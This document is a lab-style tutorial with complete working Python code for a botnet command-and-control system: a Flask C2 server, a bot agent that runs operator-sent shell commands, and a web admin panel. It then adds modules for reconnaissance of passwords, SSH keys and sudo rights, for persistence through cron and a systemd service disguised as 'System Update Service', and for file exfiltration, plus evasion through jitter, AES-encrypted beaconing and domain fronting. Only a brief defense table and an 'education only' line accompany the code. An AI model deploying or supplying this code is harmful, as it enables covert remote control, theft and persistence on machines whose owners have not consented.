# Botnet Simulation — C2 Lab

## Overview

Build a fully functional Command & Control (C2) server with bot agent, admin panel, and modular command system. All in working Python — deploy on your own VMs.

### Architecture

```
 Agent (VM1) ----beacon---->  C2 Server (Flask)  <----beacon----  Agent (VM2)
                               |
                          Admin Panel (web UI)
                          http://laptop_ip:9090
```

---

## 1. Prerequisites

```bash
sudo apt install -y python3-pip sqlite3
pip3 install flask requests
```

---

## 2. C2 Server (Flask API)

Save as `c2_server.py`:

```python
#!/usr/bin/env python3
"""
C2 Server — Flask API for bot management.
POST /beacon     — bots check in, receive commands
POST /result     — bots submit command results
POST /admin/issue  — operator issues command to bot
GET  /admin/bots   — list all registered bots
GET  /admin/results/<bot_id> — get results for a bot
"""

from flask import Flask, request, jsonify
import sqlite3
import datetime
import os

app = Flask(__name__)
DB = os.path.join(os.path.dirname(os.path.abspath(__file__)), "botnet.db")


def init_db():
    conn = sqlite3.connect(DB)
    c = conn.cursor()
    c.execute("""
        CREATE TABLE IF NOT EXISTS bots (
            id TEXT PRIMARY KEY,
            ip TEXT,
            hostname TEXT,
            username TEXT,
            os_info TEXT,
            last_seen TEXT,
            status TEXT DEFAULT 'alive'
        )
    """)
    c.execute("""
        CREATE TABLE IF NOT EXISTS commands (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            bot_id TEXT,
            command TEXT,
            result TEXT,
            issued_at TEXT,
            completed_at TEXT
        )
    """)
    conn.commit()
    conn.close()


init_db()


@app.route("/beacon", methods=["POST"])
def beacon():
    """Bot checks in and gets any pending commands."""
    data = request.get_json(force=True)
    bot_id = data.get("id", "unknown")
    ip = request.remote_addr
    hostname = data.get("hostname", "unknown")
    username = data.get("user", "unknown")
    os_info = data.get("os", "unknown")
    now = datetime.datetime.utcnow().isoformat()

    conn = sqlite3.connect(DB)
    c = conn.cursor()
    c.execute(
        """INSERT OR REPLACE INTO bots
           (id, ip, hostname, username, os_info, last_seen, status)
           VALUES (?, ?, ?, ?, ?, ?, 'alive')""",
        (bot_id, ip, hostname, username, os_info, now),
    )
    conn.commit()

    c.execute(
        "SELECT id, command FROM commands WHERE bot_id=? AND result IS NULL ORDER BY id ASC LIMIT 1",
        (bot_id,),
    )
    cmd = c.fetchone()
    conn.close()

    if cmd:
        return jsonify({"cmd_id": cmd[0], "command": cmd[1]})
    return jsonify({"cmd_id": None, "command": ""})


@app.route("/result", methods=["POST"])
def result():
    """Bot submits command execution result."""
    data = request.get_json(force=True)
    cmd_id = data.get("cmd_id")
    result_text = data.get("result", "")

    conn = sqlite3.connect(DB)
    c = conn.cursor()
    c.execute(
        "UPDATE commands SET result=?, completed_at=? WHERE id=?",
        (result_text, datetime.datetime.utcnow().isoformat(), cmd_id),
    )
    conn.commit()
    conn.close()
    return jsonify({"status": "ok"})


@app.route("/admin/issue", methods=["POST"])
def issue_command():
    """Operator issues a command to a specific bot."""
    data = request.get_json(force=True)
    bot_id = data.get("bot_id")
    command = data.get("command")
    if not bot_id or not command:
        return jsonify({"status": "error", "error": "bot_id and command required"}), 400

    conn = sqlite3.connect(DB)
    c = conn.cursor()
    c.execute(
        "INSERT INTO commands (bot_id, command, issued_at) VALUES (?, ?, ?)",
        (bot_id, command, datetime.datetime.utcnow().isoformat()),
    )
    conn.commit()
    conn.close()
    return jsonify({"status": "queued", "bot_id": bot_id, "command": command})


@app.route("/admin/bots", methods=["GET"])
def list_bots():
    """List all registered bots."""
    conn = sqlite3.connect(DB)
    c = conn.cursor()
    c.execute("SELECT id, ip, hostname, username, os_info, last_seen, status FROM bots ORDER BY last_seen DESC")
    rows = c.fetchall()
    conn.close()
    bots = [
        {
            "id": r[0],
            "ip": r[1],
            "hostname": r[2],
            "user": r[3],
            "os": r[4],
            "last_seen": r[5],
            "status": r[6],
        }
        for r in rows
    ]
    return jsonify({"bots": bots})


@app.route("/admin/results/<bot_id>", methods=["GET"])
def show_results(bot_id):
    """Get command execution results for a specific bot."""
    conn = sqlite3.connect(DB)
    c = conn.cursor()
    c.execute(
        "SELECT command, result, issued_at, completed_at FROM commands WHERE bot_id=? AND result IS NOT NULL ORDER BY id DESC LIMIT 50",
        (bot_id,),
    )
    rows = c.fetchall()
    conn.close()
    results = [
        {"command": r[0], "result": r[1], "issued_at": r[2], "completed_at": r[3]}
        for r in rows
    ]
    return jsonify({"bot_id": bot_id, "results": results})


if __name__ == "__main__":
    app.run(host="0.0.0.0", port=8080, debug=False)
```

### Start the C2 server

```bash
python3 c2_server.py &
# C2 API running on http://0.0.0.0:8080
```

---

## 3. Bot Agent

Save as `bot_agent.py` — deploy on your target VMs:

```python
#!/usr/bin/env python3
"""
Bot Agent — checks into C2 server, executes commands, returns results.
Change C2_URL to your server's IP before deploying.
"""

import socket
import os
import platform
import subprocess
import requests
import time
import uuid
import sys

C2_URL = "http://192.168.1.100:8080"   # CHANGE THIS
BOT_ID = str(uuid.uuid4())[:8]
BEACON_INTERVAL = 10  # seconds


def get_system_info():
    return {
        "id": BOT_ID,
        "hostname": socket.gethostname(),
        "user": os.getenv("USER") or os.getenv("USERNAME") or "unknown",
        "os": f"{platform.system()} {platform.release()}",
    }


def execute_command(cmd, timeout=30):
    try:
        result = subprocess.run(
            cmd,
            shell=True,
            capture_output=True,
            text=True,
            timeout=timeout,
        )
        output = result.stdout + result.stderr
        return output if output else "(no output)"
    except subprocess.TimeoutExpired:
        return "TIMEOUT"
    except Exception as e:
        return f"ERROR: {e}"


def beacon():
    try:
        info = get_system_info()
        resp = requests.post(
            f"{C2_URL}/beacon",
            json=info,
            timeout=10,
            headers={"User-Agent": "Mozilla/5.0 (compatible; UpdateAgent/1.0)"},
        )
        data = resp.json()

        if data.get("command"):
            cmd = data["command"]
            cmd_id = data["cmd_id"]
            print(f"[{BOT_ID}] Executing: {cmd}")

            output = execute_command(cmd)
            # Truncate very large outputs
            if len(output) > 5000:
                output = output[:5000] + "\n... [truncated]"

            requests.post(
                f"{C2_URL}/result",
                json={"cmd_id": cmd_id, "result": output},
                timeout=10,
            )
            print(f"[{BOT_ID}] Result sent ({len(output)} bytes)")

    except requests.exceptions.ConnectionError:
        pass  # C2 server unreachable, try again next interval
    except Exception as e:
        print(f"[{BOT_ID}] Beacon error: {e}", file=sys.stderr)


def main():
    print(f"[+] Bot {BOT_ID} started. Beacon every {BEACON_INTERVAL}s")
    print(f"[+] C2: {C2_URL}")
    print(f"[+] Host: {socket.gethostname()} ({platform.system()})")

    while True:
        beacon()
        time.sleep(BEACON_INTERVAL)


if __name__ == "__main__":
    main()
```

### Deploy to a VM

```bash
# From your laptop
scp bot_agent.py user@TARGET_VM:~/bot_agent.py
ssh user@TARGET_VM "python3 ~/bot_agent.py &"

# Or run directly on the VM
python3 bot_agent.py &
```

---

## 4. Admin Panel (Web UI)

Save as `admin_panel.py`:

```python
#!/usr/bin/env python3
"""
Admin Panel — serve the HTML control page and proxy API calls.
"""
from flask import Flask, send_from_directory
import os

app = Flask(__name__)

HTML_DIR = os.path.dirname(os.path.abspath(__file__))


@app.route("/")
def index():
    return send_from_directory(HTML_DIR, "admin.html")


if __name__ == "__main__":
    print("[+] Admin panel: http://0.0.0.0:9090")
    app.run(host="0.0.0.0", port=9090, debug=False)
```

Save as `admin.html` (in same directory):

```html
<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>C2 Admin Panel</title>
<style>
  * { box-sizing: border-box; margin: 0; padding: 0; }
  body { font-family: 'Courier New', monospace; background: #0a0a0a; color: #0f0; padding: 20px; }
  h1 { color: #0f0; border-bottom: 2px solid #0f0; padding-bottom: 10px; margin-bottom: 20px; }
  h2 { color: #0a0; margin: 20px 0 10px; }
  table { border-collapse: collapse; width: 100%; margin: 10px 0; font-size: 13px; }
  th, td { border: 1px solid #333; padding: 6px 8px; text-align: left; }
  th { background: #111; }
  tr:hover { background: #1a1a1a; }
  input, button, select { background: #111; color: #0f0; border: 1px solid #0f0; padding: 6px 10px; font-family: monospace; font-size: 14px; }
  button { cursor: pointer; }
  button:hover { background: #0f0; color: #000; }
  pre { white-space: pre-wrap; word-wrap: break-word; max-width: 600px; font-size: 12px; color: #aaa; }
  .section { margin: 15px 0; }
  .row { display: flex; gap: 10px; align-items: center; margin: 8px 0; }
  .cmd-input { flex: 1; }
  .status { display: inline-block; width: 10px; height: 10px; border-radius: 50%; margin-right: 5px; }
  .alive { background: #0f0; }
  .dead { background: #f00; }
</style>
</head>
<body>

<h1>C2 Admin Panel</h1>

<h2>Bots</h2>
<div id="bots">Loading...</div>

<h2>Issue Command</h2>
<div class="section">
  <div class="row">
    <input id="bot_id" placeholder="Bot ID" size="12">
    <input id="command" placeholder="Command (e.g. whoami)" class="cmd-input" size="50">
    <button onclick="issueCommand()">Send</button>
  </div>
  <div class="row">
    <button onclick="broadcast()">Broadcast to All</button>
    <select id="quick_cmd" onchange="document.getElementById('command').value=this.value">
      <option value="">-- Quick Commands --</option>
      <option value="whoami">whoami</option>
      <option value="id">id</option>
      <option value="uname -a">uname -a</option>
      <option value="hostname">hostname</option>
      <option value="ip addr">ip addr</option>
      <option value="ps aux">ps aux</option>
      <option value="cat /etc/passwd">cat /etc/passwd</option>
      <option value="ls -la /home">ls -la /home</option>
      <option value="who">who</option>
      <option value="last">last</option>
      <option value="df -h">df -h</option>
      <option value="ss -tulpn">ss -tulpn</option>
    </select>
  </div>
</div>

<h2>Results</h2>
<div class="row">
  <input id="result_bot" placeholder="Bot ID" size="12">
  <button onclick="getResults()">Get Results</button>
  <button onclick="clearResults()">Clear</button>
</div>
<div id="results"></div>

<script>
const C2_API = 'http://localhost:8080';

async function refreshBots() {
  try {
    const r = await fetch(`${C2_API}/admin/bots`);
    const data = await r.json();

    if (!data.bots || data.bots.length === 0) {
      document.getElementById('bots').innerHTML = '<p>No bots connected</p>';
      return;
    }

    let html = '<table><tr><th>ID</th><th>IP</th><th>Hostname</th><th>User</th><th>OS</th><th>Last Seen</th></tr>';
    for (const b of data.bots) {
      html += `<tr>
        <td><b>${b.id}</b></td>
        <td>${b.ip}</td>
        <td>${b.hostname}</td>
        <td>${b.user}</td>
        <td style="font-size:11px">${b.os}</td>
        <td>${new Date(b.last_seen + 'Z').toLocaleTimeString()}</td>
      </tr>`;
    }
    html += '</table>';
    document.getElementById('bots').innerHTML = html;
  } catch (e) {
    document.getElementById('bots').innerHTML = '<p style="color:red">Cannot reach C2 server</p>';
  }
}

async function issueCommand() {
  const botId = document.getElementById('bot_id').value.trim();
  const cmd = document.getElementById('command').value.trim();
  if (!cmd) return alert('Enter a command');

  const botIds = botId ? [botId] : [];
  if (botIds.length === 0 && !confirm('No bot ID specified. Broadcast to ALL bots?')) return;

  if (botIds.length === 0) {
    // Get all bot IDs for broadcast
    const r = await fetch(`${C2_API}/admin/bots`);
    const data = await r.json();
    for (const b of data.bots) botIds.push(b.id);
  }

  for (const bid of botIds) {
    await fetch(`${C2_API}/admin/issue`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ bot_id: bid, command: cmd })
    });
  }

  alert(`Command sent to ${botIds.length} bot(s): ${cmd}`);
}

async function broadcast() {
  document.getElementById('bot_id').value = '';
  issueCommand();
}

async function getResults() {
  const botId = document.getElementById('result_bot').value.trim();
  if (!botId) return alert('Enter bot ID');

  const r = await fetch(`${C2_API}/admin/results/${botId}`);
  const data = await r.json();

  let html = `<h3>Results for ${botId}</h3><table><tr><th>Command</th><th>Result</th><th>Completed</th></tr>`;
  for (const res of data.results || []) {
    html += `<tr>
      <td style="color:#0ff">${res.command}</td>
      <td><pre>${res.result || '(pending)'}</pre></td>
      <td style="font-size:11px">${res.completed_at || '...'}</td>
    </tr>`;
  }
  html += '</table>';
  document.getElementById('results').innerHTML = html;
}

function clearResults() {
  document.getElementById('results').innerHTML = '';
}

// Auto-refresh bots every 5 seconds
setInterval(refreshBots, 5000);
refreshBots();
</script>
</body>
</html>
```

### Start admin panel

```bash
python3 admin_panel.py &
# Admin panel at http://YOUR_IP:9090
```

---

## 5. Extended Bot Modules

Add these to `bot_agent.py` for more capabilities:

### Recon module

```python
import json

def recon_module():
    """Run a full recon sweep and return structured results."""
    cmds = {
        "system": "uname -a",
        "hostname": "hostname",
        "user": "whoami",
        "passwd": "cat /etc/passwd 2>/dev/null | head -20",
        "hosts": "cat /etc/hosts 2>/dev/null",
        "network": "ip addr 2>/dev/null || ifconfig 2>/dev/null",
        "listening": "ss -tulpn 2>/dev/null",
        "processes": "ps aux 2>/dev/null | head -20",
        "users": "who 2>/dev/null",
        "ssh_keys": "ls -la ~/.ssh/ 2>/dev/null; cat ~/.ssh/authorized_keys 2>/dev/null",
        "cron": "crontab -l 2>/dev/null; cat /etc/crontab 2>/dev/null",
        "sudo": "sudo -l 2>/dev/null",
        "disk": "df -h 2>/dev/null",
    }
    results = {}
    for name, cmd in cmds.items():
        results[name] = execute_command(cmd, timeout=10)
    return json.dumps(results, indent=2)
```

### Persistence module

```python
def install_persistence():
    """Install persistence via crontab and systemd (if root)."""
    script_path = os.path.abspath(__file__)

    # Crontab persistence
    cron_cmd = f'(crontab -l 2>/dev/null; echo "@reboot /usr/bin/python3 {script_path} &") | crontab -'
    r1 = execute_command(cron_cmd)

    # Systemd persistence (requires root)
    if os.geteuid() == 0:
        svc = f"""[Unit]
Description=System Update Service
After=network.target
[Service]
Type=simple
ExecStart=/usr/bin/python3 {script_path}
Restart=always
RestartSec=10
[Install]
WantedBy=multi-user.target"""
        with open("/etc/systemd/system/sys-update.service", "w") as f:
            f.write(svc)
        execute_command("systemctl daemon-reload")
        execute_command("systemctl enable sys-update.service")
        execute_command("systemctl start sys-update.service")
        return "Persistence installed: cron + systemd service"
    return f"Persistence installed: cron only (need root for systemd)"
```

### File exfiltration

```python
import base64

def exfil_file(filepath):
    """Read a file, base64 encode it, and return for exfiltration."""
    try:
        with open(filepath, "rb") as f:
            data = base64.b64encode(f.read()).decode()
        return f"FILE:{filepath}:{data}"
    except Exception as e:
        return f"ERROR reading {filepath}: {e}"
```

### Jitter (C2 traffic pattern obfuscation)

```python
import random

def jittered_sleep(base_seconds, jitter_percent=30):
    """Sleep with random jitter to avoid beacon pattern detection."""
    jitter = base_seconds * (jitter_percent / 100.0)
    sleep_time = base_seconds + random.uniform(-jitter, jitter)
    time.sleep(max(1, sleep_time))
```

---

## 6. Full Lab Startup Script

```bash
#!/bin/bash
# start-botnet-lab.sh — fire up the full botnet simulation

LAB_DIR="$(dirname "$(readlink -f "$0")")"
cd "$LAB_DIR"

# Find laptop IP
LAPTOP_IP=$(ip route get 1 2>/dev/null | awk '{print $7; exit}' ||
            ip addr show | grep "inet " | grep -v 127.0.0.1 | awk '{print $2}' | cut -d/ -f1 | head -1)

echo "========================================="
echo " Botnet Simulation Lab"
echo " C2 Server IP: $LAPTOP_IP"
echo "========================================="

# Start C2 server
echo "[*] Starting C2 server on port 8080..."
python3 c2_server.py &
C2_PID=$!
sleep 1

# Start admin panel
echo "[*] Starting admin panel on port 9090..."
python3 admin_panel.py &
ADMIN_PID=$!
sleep 1

echo ""
echo "========================================="
echo " Lab Ready"
echo "========================================="
echo " C2 API:    http://$LAPTOP_IP:8080"
echo " Admin:     http://$LAPTOP_IP:9090"
echo ""
echo " Update bot_agent.py: C2_URL = 'http://$LAPTOP_IP:8080'"
echo " Then deploy: scp bot_agent.py user@VM:~/ && ssh user@VM 'python3 ~/bot_agent.py &'"
echo ""
echo " Or test locally:"
echo "   python3 bot_agent.py &"
echo ""
echo " Press Ctrl+C to stop all services"
echo "========================================="

cleanup() {
    echo ""
    echo "[*] Stopping services..."
    kill $C2_PID $ADMIN_PID 2>/dev/null
    echo "[*] Cleanup complete"
}
trap cleanup INT TERM

wait
```

---

## 7. Concealment Techniques

### AES-encrypted beaconing

```bash
pip3 install pycryptodome
```

```python
from Crypto.Cipher import AES
import base64

AES_KEY = b"16bytekey1234567"  # Pre-shared key (must be 16, 24, or 32 bytes)

def encrypt_payload(plaintext):
    cipher = AES.new(AES_KEY, AES.MODE_GCM)
    ciphertext, tag = cipher.encrypt_and_digest(plaintext.encode())
    return base64.b64encode(cipher.nonce + tag + ciphertext).decode()

def decrypt_payload(encoded):
    raw = base64.b64decode(encoded)
    nonce, tag, ciphertext = raw[:16], raw[16:32], raw[32:]
    cipher = AES.new(AES_KEY, AES.MODE_GCM, nonce=nonce)
    return cipher.decrypt_and_verify(ciphertext, tag).decode()
```

### Domain fronting (hiding C2 behind CDN)

```
Instead of:        http://192.168.1.100:8080/beacon
Use:               https://yourdomain.cloudfront.net/api/health-check

Traffic:   Agent --> CloudFront CDN --> Origin server (your C2)
           [trusted CDN IPs]          [hidden]
```

### Randomized beacon intervals

```python
import random
# Replace the fixed BEACON_INTERVAL with:
time.sleep(random.randint(30, 120))  # 30s to 2min, random
```

---

## Defense Notes

| Defense | How It Works |
|---|---|
| **DNS sinkholing** | Redirect known C2 domains to sinkhole IPs |
| **EDR/NGAV** | Detect beacon patterns, script execution, anomalous network behavior |
| **Network monitoring** | Periodic outbound connections with HTTP POST to same endpoint |
| **YARA rules** | Signature-based detection of bot binaries and scripts |
| **Egress firewall rules** | Default-deny outbound; whitelist only approved destinations |
| **Application control** | Only allow signed/approved binaries to execute |
| **Honeypots** | Deploy fake services that bots attempt to connect to |

---

## Security Notes

- **Education only** — deploying on machines you don't own is a crime
- The C2 server binds to all interfaces — use firewall rules or bind to 127.0.0.1 for testing
- After the lab: `kill` the python processes; `rm botnet.db`
- This architecture matches real-world botnet C2 patterns — understanding it helps defense
- Real botnets use additional layers: P2P fallback, DGA (domain generation algorithms), encrypted tunnels
